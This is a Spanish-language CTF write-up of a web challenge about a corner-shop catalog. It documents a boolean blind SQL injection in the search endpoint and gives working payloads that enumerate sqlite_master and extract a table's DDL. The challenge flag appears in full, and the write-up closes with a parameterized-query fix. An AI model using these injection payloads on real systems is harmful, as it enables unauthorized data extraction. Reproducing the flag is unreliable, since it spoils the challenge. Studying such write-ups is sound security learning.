# Pulpería Doña Ana

- **Categoría:** Web — 200 pts (medium)
- **Autor:** spiedra
- **Instancia:** http://chals.tropicalhunters.com:9012
- **Flag:** `TH{fiado_hasta_el_viernes_12}`

## Enunciado (verbatim)

> Doña Ana por fin puso su pulpería en internet. El catálogo tiene un buscador
> para encontrar el café, la natilla y la salsa sin tener que llamarla.
>
> Dicen que Doña Ana también pasó a la computadora el famoso cuaderno de fiados,
> pero ninguna página lo muestra. Lo que buscas no está en ninguna línea del
> cuaderno, sino en cómo Doña Ana lo armó.

## Vulnerabilidad

**Inyección SQL (SQLi) booleana cegada** en el buscador del catálogo.

El endpoint `GET /api/productos/buscar?q=` concatena el texto del usuario
dentro de la consulta SQL sin parametrizar:

```js
// roto — el usuario controla la condición WHERE
const rows = db.all(
  `SELECT id, nombre, descripcion, precio, eliminado
   FROM productos WHERE nombre LIKE '%${q}%' OR descripcion LIKE '%${q}%'`
);
```

No hay UNION (el número de columnas/cierre de paréntesis nunca dio con la
sintaxis del backend) ni salida de errores al cliente, pero **sí hay un oracle
booleano**: la respuesta distingue "hay filas" (`status: ok` con `data` no
vacío) de "no hay filas" (`data: []`). Eso basta para extraer cualquier texto
carácter a carácter.

## Explotación

### 1. Plantilla del oracle

```
q = ' AND (<cond>) AND '1
```

- `<cond>` verdadera → `19` filas (todo el catálogo).
- `<cond>` falsa → `0` filas.

Verificado en vivo:

```
' AND (1=1) AND '1   -> 19 filas
' AND (1=0) AND '1   -> 0 filas
```

El `'1` al final cierra el `LIKE '%...'` restante sin romper la consulta.
`'` suelto a menudo no produce error (el backend traga el error), pero `x'`,
`'x`, `--`, `/*`, `#` tras el `'` sí fallan — o sea que hay filtro de
errores, no de entrada.

### 2. La pista del enunciado

> "Lo que buscas no está en ninguna línea del cuaderno, sino en cómo Doña Ana
> lo armó."

La flag **no está en ninguna fila** de `cuaderno_de_fiados` (ni de ninguna
tabla): está en el **DDL**, en la definición de la tabla. Hay que leer
`sqlite_master`.

### 3. Enumerar tablas

```sql
' AND ((SELECT count(*) FROM sqlite_master WHERE type='table')>0) AND '1
```

Búsqueda binaria del conteo y luego del nombre de cada tabla:

```
TABLE[0] = productos
TABLE[1] = cuaderno_de_fiados
```

### 4. Leer el DDL (aquí vive la flag)

```sql
' AND ((SELECT sql FROM sqlite_master WHERE type='table' LIMIT 1 OFFSET 1) LIKE 'CREATE TABLE cuaderno%') AND '1
```

Extracción completa por binaria sobre `unicode(substr(...))`:

```sql
CREATE TABLE cuaderno_de_fiados (
  id INTEGER PRIMARY KEY,
  vecino TEXT NOT NULL,
  debe INTEGER NOT NULL,
  nota TEXT CHECK (nota IS NULL OR nota <> 'TH{fiado_hasta_el_viernes_12}')
)
```

La flag está dentro de una **constraint `CHECK`**: la columna `nota` no puede
contener ese valor. Es el "cómo lo armó" del enunciado — Doña Ana prohibió
la flag en vez de guardarla.

### 5. Derivación

El `CHECK` es legible en claro dentro del DDL. Se extrae el substring entre
`nota <> '` y `'`:

```
TH{fiado_hasta_el_viernes_12}
```

## Qué se probó que no sirvió

- **UNION SELECT**: varias cantidades de columnas y cierres de paréntesis;
  el backend devolvía siempre el error genérico `No pudimos completar la
  búsqueda`.
- **`'` suelto**: casi nunca error — no hay oracle de errores.
- **Buscar la flag en filas**: `LIKE '%TH{%'` sobre todas las tablas → 0 filas.
  Confirmado que la flag no es dato, es esquema.

## Causa raíz

La consulta arma el WHERE con interpolación de strings del usuario:

```js
// roto
`... WHERE nombre LIKE '%${q}%'`

// corregido: parámetros preparados
db.all("... WHERE nombre LIKE ? OR descripcion LIKE ?", [`%${q}%`, `%${q}%`])
```

Aprendizajes clave:

1. **El oracle booleano basta.** Sin errores y sin UNION no estás ciego de
   verdad: `filas > 0` vs `filas == 0` es un bit por consulta.
2. **"No está en ninguna línea" es literal.** Cuando el enunciado insiste en
   la *estructura*, mira `sqlite_master` (o `information_schema` en otros
   SGBD): constraints, defaults y comentarios también guardan secretos.
3. **Una `CHECK` que prohíbe la flag** es una forma de esconderla a la vista:
   la constraint es parte del esquema, no de los datos.
4. **Filtrar errores no es filtrar entrada.** El mensaje genérico solo
   oculta el detalle; la condición seguía evaluándose.

## Reproducción

```sh
python3 web-02-pulperia-dona-ana/solve.py
```

El script hace extracción booleana cegada contra `:9012`, lee el DDL de
`cuaderno_de_fiados` desde `sqlite_master`, recorta la flag del `CHECK` y la
imprime. Solo stdlib (`urllib`, `json`).

> Instancia compartida: las filas del catálogo pueden cambiar entre
> ejecuciones, pero el DDL es estable mientras no reinicien el servicio.
